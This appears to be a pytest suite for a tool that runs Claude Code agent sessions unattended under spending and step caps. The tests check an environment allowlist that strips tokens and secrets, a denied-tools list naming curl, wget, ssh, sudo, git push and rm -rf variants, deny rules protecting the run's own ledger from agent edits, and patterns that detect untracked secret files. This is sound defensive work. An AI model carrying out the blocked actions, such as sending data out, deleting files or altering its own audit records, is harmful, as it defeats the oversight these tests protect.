"""Tests for `goals run --unattended`, `--resume`, `--stop` and `--status` (goals.run_command).

Real goals in temp git repositories, GOALS_HOME a temp folder (conftest.py). The agent is a
stand-in that calls the engine on the temp goal; one test runs the real Claude Code agent
with a stand-in `claude` script. No model, no real `claude`, no network.
"""

from __future__ import annotations

import encodings.aliases
import hashlib
import io
import json
import os
import re
import signal
import stat
import subprocess
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

import pytest
from typer.main import get_command
from typer.testing import CliRunner

from goals import cli as goals_cli
from goals import run_command
from goals.agent_hooks import record_user_prompt
from goals.checkpoint_workflows import record_checkpoint
from goals.cli import app, echo_safely
from goals.decision_workflows import record_decision
from goals.mode_a import build_mode_a_plan
from goals.models import (
    CheckpointKind,
    CheckpointStatus,
    DecisionOption,
    Event,
    EventType,
    Evidence,
    Verification,
)
from goals.models import Decision as Question
from goals.phase_workflows import (
    accept_phase,
    record_phase_evidence,
    review_phase_workflow,
    verify_phase_workflow,
)
from goals.run_claude import stop_leftover_sessions
from goals.run_command import (
    ALLOWED_TOOLS,
    BASE_ENV,
    CLAUDE_LOGIN_ENV,
    DEFAULT_LIMITS,
    DENIED_TOOLS,
    GOALS_ENV,
    Limits,
    RunOptions,
    ask_to_stop,
    check_resume_limits,
    encodable,
    find_plugin_dir,
    new_caps,
    new_run_id,
    recover_session,
    run_notify,
    session_env,
    signals_as_ctrl_c,
    start_run,
    status_text,
    step_shares,
    tool_rules,
    untracked_secrets,
)
from goals.run_loop import LEDGER_NAME, RUNS_FOLDER, check_run_id
from goals.runner.decide import StepOutcome
from goals.runner.ledger import Caps, Ledger, close_step, load_ledger, start_step
from goals.runner.lock import acquire_lock, release_lock
from goals.runner.stop import STOP_NAME
from goals.runtime import append_event, create_goal, load_active_snapshot

#: Written out here, not read from the code, so a change there must change the tests too.
DONE, REFUSED, NEEDS_YOU, CAP_HIT, STUCK, STOPPED = 0, 1, 2, 3, 4, 130
AGENT_ERROR = 5
UNATTENDED = "GOALS_UNATTENDED"
SRC = Path(run_command.__file__).resolve().parents[1]
REPO = SRC.parent
cli = CliRunner()


@pytest.fixture(autouse=True)
def _restore_unattended(monkeypatch) -> None:
    """The command sets GOALS_UNATTENDED in its own process; put it back after each test.

    conftest.py removed it; set-then-delete makes monkeypatch remove it again at the end.
    """
    monkeypatch.setenv(UNATTENDED, "x")
    monkeypatch.delenv(UNATTENDED)


@pytest.fixture(autouse=True)
def _goals_on_path(tmp_path_factory, monkeypatch) -> Path:
    """A stand-in `goals` first on PATH: the command refuses to start sessions that could
    not find one, and the tests must not depend on where this machine has it."""
    folder = tmp_path_factory.mktemp("goals-bin")
    program = folder / "goals"
    program.write_text("#!/bin/sh\nexit 0\n")
    program.chmod(0o755)
    monkeypatch.setenv("PATH", f"{folder}{os.pathsep}{os.environ['PATH']}")
    return program


# --- Temp repositories and goals ------------------------------------------------------------


def git(folder: Path, *args: str) -> str:
    return subprocess.run(["git", *args], cwd=folder, check=True, capture_output=True,
                          text=True).stdout


def repo(base: Path, *, branch: str = "feature", name: str = "repo") -> Path:
    """A git repo with one commit, on `branch`."""
    folder = base / name
    folder.mkdir(parents=True)
    git(folder, "init", "-q", "-b", branch)
    git(folder, "config", "user.email", "t@e.com")
    git(folder, "config", "user.name", "T")
    (folder / "README.md").write_text("# demo\n")
    git(folder, "add", "-A")
    git(folder, "commit", "-q", "-m", "init")
    return folder


def goal_repo(base: Path) -> Path:
    """A repo on a feature branch holding one goal, `ship-it`, worked in place."""
    folder = repo(base)
    create_goal("ship it", folder, workspace="in_place")
    return folder


def goal_dir(folder: Path, goal_id: str = "ship-it") -> Path:
    return folder / ".agent-workflow" / "goals" / goal_id


def runs(folder: Path, goal_id: str = "ship-it") -> Path:
    return goal_dir(folder, goal_id) / RUNS_FOLDER


def files(*roots: Path) -> dict[str, str]:
    return {str(path): hashlib.sha256(path.read_bytes()).hexdigest()
            for root in roots for path in sorted(root.rglob("*"))
            if path.is_file() and not path.is_symlink() and ".git" not in path.parts}


# --- What the stand-in agent does on the goal (real engine calls) ---------------------------


def the_person_said_yes(folder: Path) -> None:
    """The person's yes on record, so an unattended session may accept the first phase."""
    record_checkpoint(folder, "P1", "confirm-outcome", kind=CheckpointKind.UNDERSTANDING,
                      status=CheckpointStatus.NEEDS_USER)
    assert record_user_prompt(folder, "yes, that is what I want") == 1
    reply = load_active_snapshot(folder).user_messages[-1].message_id
    record_checkpoint(folder, "P1", "confirm-outcome", status=CheckpointStatus.PASSED,
                      user_message_id=reply)


def accept_current_phase(folder: Path) -> None:
    """One phase done for real. Unattended, the first needs the person's yes on record first:
    a step that recorded it itself would be stopped by the run's tripwire."""
    snapshot = load_active_snapshot(folder)
    phase = next(p for p in snapshot.phases if p.phase_id == snapshot.current_phase)
    checks = [Verification(covers=f"{phase.phase_id}.C{n}", kind="auto",
                           command="test -f README.md")
              for n in range(1, len(phase.acceptance_criteria) + 1)]
    record_phase_evidence(folder, phase.phase_id,
                          Evidence(acceptance_met=["done"], verifications=checks))
    verify_phase_workflow(folder, phase.phase_id)
    assert review_phase_workflow(folder, phase.phase_id).verdict == "pass"
    accept_phase(folder, phase.phase_id)


def decide_something(folder: Path) -> None:
    record_decision(folder, question="Which store?", choice="sqlite", decided_by="agent")


class StandIn:
    """A stand-in for `claude_agent`: called with the agent's options, it keeps them and
    returns an agent that does `act` in the step's folder each step."""

    def __init__(self, act=None, *, cost: float = 0.25, interrupt_at: int | None = None) -> None:
        self.act, self.cost, self.interrupt_at = act, cost, interrupt_at
        self.options: dict | None = None
        self.requests: list = []
        self.environ_seen: list[str | None] = []

    def __call__(self, **options):
        self.options = options
        return self.step

    def step(self, request) -> StepOutcome:
        self.requests.append(request)
        self.environ_seen.append(os.environ.get(UNATTENDED))
        if self.interrupt_at == len(self.requests):
            raise KeyboardInterrupt
        if self.act is not None:
            self.act(request.folder)
        return StepOutcome(state="ok", cost_usd=self.cost, tokens=100, seconds=60.0)


class Output:
    def __init__(self) -> None:
        self.out: list[str] = []
        self.err: list[str] = []

    @property
    def text(self) -> str:
        return "\n".join(self.out + self.err)


def start(folder: Path, agent=None, *, out: Output | None = None, environ=None, **options) -> int:
    """`start_run` on `folder` with a stand-in agent and fixed ids."""
    out = out if out is not None else Output()
    options.setdefault("limits", Limits(max_usd=5.0))
    options.setdefault("claude_bin", sys.executable)
    ids = iter(range(1, 1000))
    return start_run(RunOptions(**options), cwd=folder,
                     environ=environ if environ is not None else {"PATH": os.environ["PATH"]},
                     out=out.out.append, err=out.err.append, make_agent=agent or StandIn(),
                     now=lambda: datetime(2026, 12, 7, 10, 15, tzinfo=timezone.utc),
                     token=lambda: "abc123", clock=lambda: "2026-12-07T10:15:00+00:00",
                     new_session_id=lambda: f"00000000-0000-4000-8000-{next(ids):012d}")


# --- The defaults the owner approved ---------------------------------------------------------


def test_the_approved_defaults_are_the_ones_in_the_table() -> None:
    assert dict(DEFAULT_LIMITS) == {"max_hours": 4.0, "step_minutes": 30.0, "max_steps": 25,
                                    "max_failed_reviews": 3, "max_stalled_steps": 3,
                                    "step_share": 0.1}
    caps = new_caps(Limits(max_usd=5.0))
    assert caps == Caps(money_usd=5.0, tokens=None, active_hours=4.0, step_minutes=30.0,
                        max_steps=25, max_failed_reviews=3, max_stalled_steps=3)
    assert step_shares(caps, None) == (0.5, None)


@pytest.mark.parametrize(("option", "value", "cap", "expected"), [
    ("max_usd", 12.0, "money_usd", 12.0),
    ("max_tokens", 9000, "tokens", 9000),
    ("max_hours", 1.5, "active_hours", 1.5),
    ("step_minutes", 10.0, "step_minutes", 10.0),
    ("max_steps", 7, "max_steps", 7),
    ("max_failed_reviews", 1, "max_failed_reviews", 1),
    ("max_stalled_steps", 9, "max_stalled_steps", 9),
])
def test_each_limit_can_be_changed_for_one_run(option, value, cap, expected) -> None:
    limits = Limits(**{"max_usd": 5.0, option: value})
    assert getattr(new_caps(limits), cap) == expected


def test_one_session_may_spend_a_tenth_of_each_cap_unless_told_otherwise() -> None:
    caps = new_caps(Limits(max_usd=5.0, max_tokens=1000))
    assert step_shares(caps, None) == (0.5, 100)
    assert step_shares(caps, 0.25) == (1.25, 250)


def test_a_money_cap_is_required_and_a_token_cap_alone_is_refused() -> None:
    with pytest.raises(run_command.GoalsError, match="--max-usd"):
        new_caps(Limits())
    with pytest.raises(run_command.GoalsError, match="--max-tokens alone is not enough"):
        new_caps(Limits(max_tokens=50_000))


@pytest.mark.parametrize("limits", [
    Limits(max_usd=0.0), Limits(max_usd=-1.0), Limits(max_usd=float("nan")),
    Limits(max_usd=float("inf")), Limits(max_usd=5.0, max_steps=0),
    Limits(max_usd=5.0, step_share=0.0), Limits(max_usd=5.0, step_share=1.5),
])
def test_a_limit_that_is_not_a_usable_number_is_refused(limits) -> None:
    with pytest.raises(run_command.GoalsError, match="must be"):
        new_caps(limits)


def test_a_session_share_under_one_cent_or_one_token_is_refused() -> None:
    with pytest.raises(run_command.GoalsError, match="under one cent"):
        step_shares(new_caps(Limits(max_usd=0.05)), None)
    with pytest.raises(run_command.GoalsError, match="under one token"):
        step_shares(new_caps(Limits(max_usd=5.0, max_tokens=5)), None)


# --- The environment, the tools, the plugin folder, run ids ----------------------------------


def test_sessions_get_only_the_allowlist_and_what_is_named() -> None:
    environ = {"PATH": "/bin", "HOME": "/home/x", "LANG": "C", "ANTHROPIC_API_KEY": "sk-1",
               "CLAUDE_CONFIG_DIR": "/cfg", "GITHUB_TOKEN": "ghp_secret",
               "AWS_SECRET_ACCESS_KEY": "aws-secret", "DATABASE_URL": "postgres://u:p@h/db",
               "GOALS_ENFORCE": "1", "MY_TOOL_HOME": "/opt/tool"}

    assert session_env(environ) == {"PATH": "/bin", "HOME": "/home/x", "LANG": "C",
                                    "ANTHROPIC_API_KEY": "sk-1", "CLAUDE_CONFIG_DIR": "/cfg"}
    passed = session_env(environ, ["MY_TOOL_HOME"])
    assert passed["MY_TOOL_HOME"] == "/opt/tool"
    assert not {"GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "DATABASE_URL", "GOALS_ENFORCE"} & set(
        passed)


def test_the_allowlist_holds_the_approved_names_once() -> None:
    assert BASE_ENV == ("PATH", "HOME", "LANG", "TERM", "USER", "SHELL", "TMPDIR")
    assert GOALS_ENV == ("GOALS_HOME",)
    names = (*BASE_ENV, *GOALS_ENV, *CLAUDE_LOGIN_ENV)
    assert len(names) == len(set(names))
    assert {"ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN", "CLAUDE_CODE_OAUTH_TOKEN",
            "ANTHROPIC_BASE_URL", "CLAUDE_CODE_USE_BEDROCK", "CLAUDE_CODE_USE_VERTEX",
            "CLAUDE_CODE_USE_FOUNDRY", "CLAUDE_CONFIG_DIR"} <= set(CLAUDE_LOGIN_ENV)
    assert [name for name in names if name.startswith("GOALS_")] == ["GOALS_HOME"]
    assert not [name for name in names if name.startswith(("GITHUB", "GH_"))]


def test_goals_home_reaches_the_session_when_it_is_set_here() -> None:
    # The session's own `goals` commands and hooks must use the folder the runner uses.
    assert session_env({"PATH": "/bin", "GOALS_HOME": "/tmp/gh"}) == {
        "PATH": "/bin", "GOALS_HOME": "/tmp/gh"}
    assert "GOALS_HOME" not in session_env({"PATH": "/bin"})


def test_the_session_gets_the_runners_goals_home(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    agent = StandIn()
    home = os.environ["GOALS_HOME"]  # a temp folder (conftest.py)
    start(folder, agent, environ={"PATH": os.environ["PATH"], "GOALS_HOME": home},
          limits=Limits(max_usd=5.0, max_steps=1))
    assert agent.options["base_env"]["GOALS_HOME"] == home


@pytest.mark.parametrize(("names", "says"), [
    (["NOT_SET_ANYWHERE"], "is not set here"),
    (["BAD-NAME"], "is not an environment variable name"),
])
def test_a_pass_env_name_that_cannot_be_passed_is_refused(names, says) -> None:
    with pytest.raises(run_command.GoalsError, match=says):
        session_env({"PATH": "/bin"}, names)


def test_the_tool_lists_hold_the_approved_rules_and_deny_what_the_run_trusts(tmp_path) -> None:
    goal = tmp_path / "wt"
    state = goal / ".agent-workflow" / "goals" / "g"
    (state / "runs").mkdir(parents=True)

    allowed, denied = tool_rules(goal, state, ["Bash(npm test:*)"])

    assert list(ALLOWED_TOOLS) == [
        "Bash(goals:*)", "Bash(git add:*)", "Bash(git commit:*)", "Bash(git status:*)",
        "Bash(git diff:*)", "Bash(git log:*)", "Bash(uv:*)", "Bash(python:*)",
        "Bash(python3:*)", "Bash(pytest:*)", "Bash(ls:*)", "Bash(cat:*)", "Skill"]
    assert list(DENIED_TOOLS) == [
        "Bash(git push:*)", "Bash(gh:*)", "Bash(curl:*)", "Bash(wget:*)", "Bash(ssh:*)",
        "Bash(sudo:*)", "Bash(rm -rf:*)", "Bash(rm -fr:*)", "Bash(rm -r -f:*)",
        "Bash(rm -f -r:*)", "Bash(rm -Rf:*)", "Bash(rm -fR:*)",
        "Bash(rm --recursive --force:*)", "Bash(goals run:*)"]
    assert allowed[:len(ALLOWED_TOOLS)] == list(ALLOWED_TOOLS)
    assert allowed[-1] == "Bash(npm test:*)"
    assert f"Bash(git -C {goal} commit:*)" in allowed
    assert f"Bash(git -C {goal} push:*)" in denied
    assert denied[:len(DENIED_TOOLS)] == list(DENIED_TOOLS)
    # An Edit rule covers every tool that edits files; `//` starts an absolute path.
    for tool in ("Edit", "Write"):
        assert f"{tool}(/{state / 'runs'}/**)" in denied
        for name in ("events.jsonl", "events.jsonl.lock", "events.jsonl.lock.takeover",
                     "goal.json"):
            assert f"{tool}(/{state / name})" in denied
    assert f"Edit(/{state}/runs/**)".startswith("Edit(//")
    assert not [rule for rule in allowed if rule in ("Edit", "Write") or "push" in rule]


def test_the_files_sessions_are_told_to_write_in_the_goal_folder_stay_writable(tmp_path) -> None:
    # The handoff tells a session to write its evidence draft and keep architecture.md
    # current, both in the goal's own folder, so the whole folder is not denied.
    folder = goal_repo(tmp_path)
    state = goal_dir(folder)
    plan = build_mode_a_plan(load_active_snapshot(folder), "claude")
    told = [Path(plan.evidence_file), Path(plan.architecture_file)]
    assert all(path.parent == state for path in told)

    _, denied = tool_rules(folder, state)

    edit_rules = [rule for rule in denied if rule.startswith(("Edit(", "Write("))]
    for path in told:
        assert not [rule for rule in edit_rules if rule[rule.index("(") + 2:-1] == str(path)]
    assert not [rule for rule in edit_rules if rule.endswith(f"{state}/**)")]


def test_a_folder_reached_through_a_symlink_is_denied_both_ways(tmp_path) -> None:
    real = tmp_path / "real"
    (real / "g" / "runs").mkdir(parents=True)
    (tmp_path / "link").symlink_to(real)
    _, denied = tool_rules(tmp_path / "link", tmp_path / "link" / "g")
    resolved = Path(os.path.realpath(real / "g"))
    for state in (tmp_path / "link" / "g", resolved):
        assert f"Edit(/{state}/runs/**)" in denied
        assert f"Edit(/{state}/events.jsonl)" in denied


def test_the_short_macos_spelling_of_a_private_folder_is_denied_too(tmp_path) -> None:
    # On macOS /var and /tmp lead to /private/var and /private/tmp; a session may name
    # either. Elsewhere there is no such pair, and only the given spelling is denied.
    state = Path(os.path.realpath(tmp_path)) / "g"
    (state / "runs").mkdir(parents=True)
    _, denied = tool_rules(tmp_path, state)
    text = str(state)
    short = text[len("/private"):] if text.startswith("/private/") else None
    if short and os.path.realpath(short) == text:
        assert f"Edit(/{short}/events.jsonl)" in denied and f"Edit(/{text}/events.jsonl)" in denied
    else:
        assert not [rule for rule in denied if "(//private/" not in rule and "private" in rule]


def test_a_goal_folder_a_rule_cannot_name_is_refused(tmp_path) -> None:
    odd = tmp_path / "a[1]" / "g"
    with pytest.raises(run_command.GoalsError, match="cannot name plainly"):
        tool_rules(tmp_path, odd)


def test_the_plugin_folder_is_the_checkout_the_package_runs_from(tmp_path) -> None:
    assert find_plugin_dir() == REPO
    assert (REPO / ".claude-plugin" / "plugin.json").is_file()
    empty = tmp_path / "not-a-plugin"
    empty.mkdir()
    assert find_plugin_dir([empty, REPO]) == REPO
    with pytest.raises(run_command.GoalsError, match="cannot find the goals plugin folder"):
        find_plugin_dir([empty])


@pytest.mark.parametrize("broken", ["another name", "no hooks"])
def test_a_folder_counts_as_the_plugin_only_with_its_name_and_its_hooks(tmp_path,
                                                                       broken) -> None:
    folder = tmp_path / "plugin"
    (folder / ".claude-plugin").mkdir(parents=True)
    (folder / "hooks").mkdir()
    name = "other" if broken == "another name" else "goals"
    (folder / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": name}))
    if broken != "no hooks":
        (folder / "hooks" / "hooks.json").write_text("{}")
    with pytest.raises(run_command.GoalsError, match="cannot find the goals plugin folder"):
        find_plugin_dir([folder])
    (folder / "hooks" / "hooks.json").write_text("{}")
    (folder / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "goals"}))
    assert find_plugin_dir([folder]) == folder.resolve()


def test_a_run_id_comes_from_the_clock_and_the_id_source() -> None:
    run_id = new_run_id(datetime(2026, 12, 7, 10, 15, 0, tzinfo=timezone.utc), "3f2a9c")
    assert run_id == "20261207-101500-3f2a9c"
    check_run_id(run_id)


# --- The secrets pre-flight ------------------------------------------------------------------


@pytest.mark.parametrize("name", [
    ".env", ".ENV", ".env.local", "config/.env.production", "prod.env", ".envrc", ".netrc",
    ".npmrc", ".pypirc", "credentials.json", "deploy.pem", "server.key", "cert.p12",
    "store.pfx", "keystore.jks", "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519",
    "keys/nested/id_ecdsa"])
def test_an_untracked_secret_file_that_git_does_not_ignore_is_found(tmp_path, name) -> None:
    folder = repo(tmp_path)
    (folder / name).parent.mkdir(parents=True, exist_ok=True)
    (folder / name).write_text("secret")
    assert untracked_secrets(folder) == [name]


def test_templates_and_public_keys_are_not_secrets(tmp_path) -> None:
    folder = repo(tmp_path)
    for name in (".env.example", ".env.sample", ".env.template", "id_rsa.pub",
                 "id_ed25519.pub", "public.pem", "docs/.ENV.EXAMPLE"):
        (folder / name).parent.mkdir(parents=True, exist_ok=True)
        (folder / name).write_text("not a secret")
    assert untracked_secrets(folder) == []


def test_ignored_tracked_and_ordinary_files_are_not_secrets(tmp_path) -> None:
    folder = repo(tmp_path)
    (folder / ".gitignore").write_text(".env\n")
    (folder / ".env").write_text("ignored")
    (folder / "tracked.pem").write_text("tracked")
    git(folder, "add", ".gitignore", "tracked.pem")
    git(folder, "commit", "-q", "-m", "tracked")
    (folder / "notes.txt").write_text("plain")
    (folder / "environment.py").write_text("plain")
    assert untracked_secrets(folder) == []


def test_the_pre_flight_says_which_file_and_how_to_fix_it(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    (folder / ".env").write_text("TOKEN=x")
    agent, out = StandIn(), Output()

    code = start(folder, agent, out=out)

    assert code == REFUSED and agent.requests == []
    assert str(folder / ".env") in out.text
    assert "move it out of the folder" in out.text
    assert "accept that risk" in out.text and ".gitignore" in out.text
    assert "even one git ignores" in out.text and "Keynote" not in out.text
    assert not runs(folder).exists()


def test_a_key_file_refusal_says_how_to_go_on_when_it_holds_no_key(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    (folder / "slides.key").write_text("a slide deck")
    out = Output()
    assert start(folder, out=out) == REFUSED
    assert "slides.key" in out.text and "cannot be told apart" in out.text


def test_an_objective_worked_in_place_is_checked_before_its_goal_is_made(tmp_path) -> None:
    folder = repo(tmp_path)
    (folder / ".env").write_text("TOKEN=x")
    out = Output()
    assert start(folder, out=out, objective="ship it") == REFUSED
    assert str(folder / ".env") in out.text and "was created" not in out.text
    assert not (folder / ".agent-workflow").exists()


def test_a_new_goals_folder_is_checked_again_once_it_is_made(tmp_path, monkeypatch) -> None:
    # A worktree starts clean, but its folder is checked again before any session.
    folder = repo(tmp_path, branch="main")
    real = run_command.start_workflow

    def start_and_drop_a_secret(*args, **kwargs):
        report = real(*args, **kwargs)
        (Path(report.snapshot.topology.worktree_path) / "id_rsa").write_text("key")
        return report

    monkeypatch.setattr(run_command, "start_workflow", start_and_drop_a_secret)
    agent, out = StandIn(), Output()
    assert start(folder, agent, out=out, objective="ship it") == REFUSED
    assert "id_rsa" in out.text and "The goal ship-it was created in" in out.text
    assert agent.requests == []


def test_a_folder_outside_git_is_refused_before_a_goal_is_made(tmp_path) -> None:
    folder = tmp_path / "plain"
    folder.mkdir()
    out = Output()
    assert start(folder, out=out, objective="make a thing") == REFUSED
    assert "not in a git repository" in out.text
    assert not (folder / ".agent-workflow").exists()


# --- The run ---------------------------------------------------------------------------------


def test_the_command_sets_unattended_and_passes_cleanup_and_recover(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    seen = {}

    def spy(folder_given, agent, **kwargs):
        seen.update(kwargs, folder=folder_given, unattended=os.environ.get(UNATTENDED))
        raise SystemExit("spy")

    with pytest.raises(SystemExit, match="spy"):
        start_run(RunOptions(limits=Limits(max_usd=5.0, max_tokens=1000),
                             claude_bin=sys.executable),
                  cwd=folder, environ={"PATH": os.environ["PATH"]}, out=print, err=print,
                  make_agent=StandIn(), loop=spy)

    assert seen["unattended"] == "1"
    assert seen["cleanup"] is stop_leftover_sessions
    assert seen["recover"] is recover_session
    assert seen["folder"] == folder and seen["goal_id"] == "ship-it"
    assert (seen["allotment_usd"], seen["allotment_tokens"]) == (0.5, 100)
    assert seen["caps"] == new_caps(Limits(max_usd=5.0, max_tokens=1000))


def test_recover_stops_the_session_the_open_steps_pid_file_names(tmp_path, monkeypatch) -> None:
    calls = []
    monkeypatch.setattr(run_command, "stop_leftover_session",
                        lambda folder, session_id: calls.append((folder, session_id)) or "said")
    step = load_ledger_step("S-1")
    assert recover_session(step, tmp_path / "step-0001") == "said"
    assert calls == [(tmp_path / "step-0001", "S-1")]


def load_ledger_step(session_id: str):
    from goals.runner.ledger import Ledger, start_step
    ledger = start_step(Ledger(caps=Caps(money_usd=1.0)), session_id=session_id, phase_id="P1",
                        started_at="t", allotment_usd=0.1)
    return ledger.open_step()


def test_the_agent_gets_the_policy_the_command_settles(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    agent = StandIn(decide_something)
    environ = {"PATH": os.environ["PATH"], "HOME": "/home/x", "GITHUB_TOKEN": "ghp_secret",
               "EXTRA": "yes"}

    code = start(folder, agent, environ=environ, model="m-small", allow=("Bash(npm test:*)",),
                 pass_env=("EXTRA",), limits=Limits(max_usd=5.0, max_steps=1))

    assert code == CAP_HIT
    options = agent.options
    assert options["model"] == "m-small"
    assert options["base_env"] == {"PATH": os.environ["PATH"], "HOME": "/home/x", "EXTRA": "yes"}
    assert options["plugin_dir"] == REPO and options["add_dir"] == folder
    assert options["claude_bin"] == sys.executable
    assert options["poll_seconds"] == run_command.POLL_SECONDS == 2.0  # an engineering value
    assert "Bash(npm test:*)" in options["allowed_tools"]
    assert f"Edit(/{runs(folder)}/**)" in options["denied_tools"]
    assert f"Edit(/{goal_dir(folder) / 'events.jsonl'})" in options["denied_tools"]
    assert "Bash(goals run:*)" in options["denied_tools"]
    assert agent.environ_seen == ["1"]


def test_no_model_given_means_none_is_passed_on(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    agent = StandIn()
    start(folder, agent, limits=Limits(max_usd=5.0, max_steps=1))
    assert agent.options["model"] is None


def test_a_run_ends_with_a_short_report(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    out = Output()

    code = start(folder, StandIn(decide_something), out=out,
                 limits=Limits(max_usd=5.0, max_steps=2))

    assert code == CAP_HIT
    report = "\n".join(out.out)
    assert "Run 20261207-101500-abc123 ended: cap reached: steps 2 of 2" in report
    assert "Exit 3: a limit was reached" in report
    assert "Steps: 2 of 2" in report and "Spent: $0.50 of $5.00" in report
    assert "Active time: 0.03 h of 4 h" in report
    assert str(runs(folder) / "20261207-101500-abc123" / LEDGER_NAME) in report
    assert "not a sandbox" in "\n".join(out.err)


def test_after_a_stop_the_report_gives_the_whole_resume_command(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    out = Output()
    environ = {"PATH": os.environ["PATH"], "EXTRA": "1"}

    code = start(folder, StandIn(decide_something, interrupt_at=2), out=out, run_id="r1",
                 environ=environ, model="m-small", allow=("Bash(npm test:*)",),
                 pass_env=("EXTRA",), limits=Limits(max_usd=5.0, step_share=0.2))

    assert code == STOPPED
    report = "\n".join(out.out)
    assert (f"cd {folder} && goals run --unattended --resume --run-id r1 --goal ship-it "
            "--step-share 0.2 --model m-small --allow 'Bash(npm test:*)' --pass-env EXTRA "
            f"--claude-bin {sys.executable}") in report
    assert ("--step-share, --model, --allow and --pass-env are not saved with the run" in
            report)


class Spender(StandIn):
    """Spends almost all of the cap in its first step; then, like the Claude Code agent,
    refuses a step whose allotment is under one cent."""

    def step(self, request) -> StepOutcome:
        self.requests.append(request)
        if request.allotment_usd < 0.01:
            return StepOutcome(state="did_not_start", cost_usd=0.0, tokens=0, seconds=0.0,
                               detail="not started: the allotment is under one cent")
        decide_something(request.folder)
        return StepOutcome(state="ok", cost_usd=0.495, tokens=100, seconds=60.0)


def test_with_under_a_cent_left_the_report_says_start_a_new_run(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    out = Output()

    code = start(folder, Spender(), out=out, run_id="r1",
                 limits=Limits(max_usd=0.5, step_share=1.0, max_stalled_steps=50))

    assert code == 5
    report = "\n".join(out.out)
    assert "--resume" not in report
    assert "start a new run (a new --run-id) with a new cap" in report


def test_a_new_run_under_a_run_id_that_exists_is_refused(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    assert start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1)) == CAP_HIT
    out = Output()
    assert start(folder, out=out, run_id="r1") == REFUSED
    assert "already has a run r1" in out.text and "--resume --run-id r1" in out.text


def test_the_header_counts_in_plain_words_and_the_warning_says_what_is_pushed(tmp_path):
    folder = goal_repo(tmp_path)
    out = Output()
    start(folder, out=out, limits=Limits(max_usd=5.0, max_steps=1, max_failed_reviews=1,
                                         max_stalled_steps=1))
    header = "\n".join(out.out)
    assert "1 session, 1 failed review on a phase, 1 stalled step" in header
    warning = " ".join(run_command.NOT_A_SANDBOX.split())
    assert "The run itself pushes nothing" in warning
    assert "Nothing is pushed" not in warning
    assert "changes land on the goal's own branch for you to review and merge" in warning
    assert "files you would not give to someone you do not know" in warning
    assert "files you would not give to someone you do not know" in " ".join(
        get_command(app).commands["run"].help.split())
    out = Output()
    start(folder, out=out, run_id="r2", limits=Limits(max_usd=5.0, max_steps=2))
    assert "2 sessions, 3 failed reviews on a phase, 3 stalled steps" in "\n".join(out.out)


def test_the_goals_program_must_be_on_the_sessions_path(tmp_path) -> None:
    # The plugin's hooks and the handoff call `goals`; PYTHONPATH and VIRTUAL_ENV are not
    # passed on, so a session runs whichever `goals` its PATH finds.
    folder = goal_repo(tmp_path)
    out = Output()
    empty = tmp_path / "empty-bin"
    empty.mkdir()
    assert start(folder, out=out, environ={"PATH": str(empty)}) == REFUSED
    assert "cannot find 'goals'" in out.text and not runs(folder).exists()


def test_the_header_says_which_goals_sessions_run_and_how_to_stop(tmp_path, _goals_on_path):
    folder = goal_repo(tmp_path)
    out = Output()
    start(folder, out=out, limits=Limits(max_usd=5.0, max_steps=1))
    header = "\n".join(out.out)
    assert f"Sessions run goals from {_goals_on_path}" in header
    assert f"From a second terminal: cd {folder} && goals run --stop" in header


def test_the_claude_program_must_be_there(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    out = Output()
    assert start(folder, out=out, claude_bin="no-such-claude-program") == REFUSED
    assert "cannot find 'no-such-claude-program'" in out.text
    assert not runs(folder).exists()


# --- Stop, status and resume against a real ledger -------------------------------------------


def test_status_shows_the_run_and_changes_nothing(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    start(folder, StandIn(decide_something), run_id="r1", limits=Limits(max_usd=5.0, max_steps=2))
    before = files(folder)

    text = status_text(goal_dir(folder))

    assert files(folder) == before
    for line in ("Goal: ship-it", "Run r1", "Steps: 2 of 2", "Spent: $0.50 of $5.00",
                 "Active time: 0.03 h of 4 h", "Why it last ended: cap reached: steps 2 of 2",
                 f"Ledger: {runs(folder) / 'r1' / LEDGER_NAME}", "Lock: not held",
                 "Stop file: none"):
        assert line in text


def test_what_earlier_runs_on_the_goal_spent_is_shown(tmp_path) -> None:
    # Each plain start gets a whole new cap, so a retry loop must be visible.
    folder = goal_repo(tmp_path)
    out = Output()
    start(folder, StandIn(decide_something), out=out, run_id="r1",
          limits=Limits(max_usd=5.0, max_steps=2))
    assert "Earlier runs" not in "\n".join(out.out)

    out = Output()
    start(folder, StandIn(decide_something), out=out, run_id="r2",
          limits=Limits(max_usd=4.0, max_steps=1))

    assert ("Earlier runs on this goal spent $0.50 of their caps ($5.00 in all, 1 run)" in
            "\n".join(out.out))
    assert ("All runs on this goal spent $0.75 of their caps ($9.00 in all, 2 runs)" in
            status_text(goal_dir(folder)))


def test_a_resumed_run_does_not_count_itself_among_the_earlier_runs(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    start(folder, StandIn(decide_something), run_id="r1", limits=Limits(max_usd=5.0,
                                                                          max_steps=2))
    start(folder, StandIn(decide_something, interrupt_at=2), run_id="r2",
          limits=Limits(max_usd=4.0, max_stalled_steps=50))
    out = Output()

    assert start(folder, StandIn(decide_something), out=out, resume=True, run_id="r2",
                 limits=Limits()) != REFUSED

    header = "\n".join(out.out)
    assert ("Earlier runs on this goal spent $0.50 of their caps ($5.00 in all, 1 run)" in
            header)


def test_status_names_a_lock_held_and_a_stop_file(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1))
    mine = acquire_lock(runs(folder), started_at="2026-12-07T11:00:00Z")
    try:
        (runs(folder) / STOP_NAME).write_text("{}")
        text = status_text(goal_dir(folder))
    finally:
        release_lock(runs(folder), mine)
